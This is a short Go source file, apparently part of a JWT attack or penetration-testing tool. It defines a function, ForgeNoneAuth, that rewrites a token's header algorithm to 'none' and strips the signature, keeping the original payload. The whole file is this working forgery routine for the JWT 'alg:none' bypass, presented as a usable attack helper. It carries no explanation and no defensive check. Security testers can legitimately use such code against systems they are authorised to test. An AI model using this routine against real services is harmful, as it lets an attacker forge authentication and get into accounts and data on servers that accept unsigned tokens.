package engine

import (
	"encoding/base64"
	"encoding/json"
	"fmt"
	"strings"
)

func ForgeNoneAuth(token string) (string, error) {
	parts := strings.Split(token, ".")
	if len(parts) != 3 {
		return "", fmt.Errorf("invalid JWT format")
	}

	headerBytes, err := base64.RawURLEncoding.DecodeString(parts[0])
	if err != nil {
		return "", err
	}

	var header map[string]interface{}
	if err := json.Unmarshal(headerBytes, &header); err != nil {
		return "", err
	}

	header["alg"] = "none"
	newHeaderBytes, err := json.Marshal(header)
	if err != nil {
		return "", err
	}
	newHeaderB64 := base64.RawURLEncoding.EncodeToString(newHeaderBytes)

	// Return Header + Payload + Empty Signature
	forgedToken := fmt.Sprintf("%s.%s.", newHeaderB64, parts[1])
	return forgedToken, nil
}
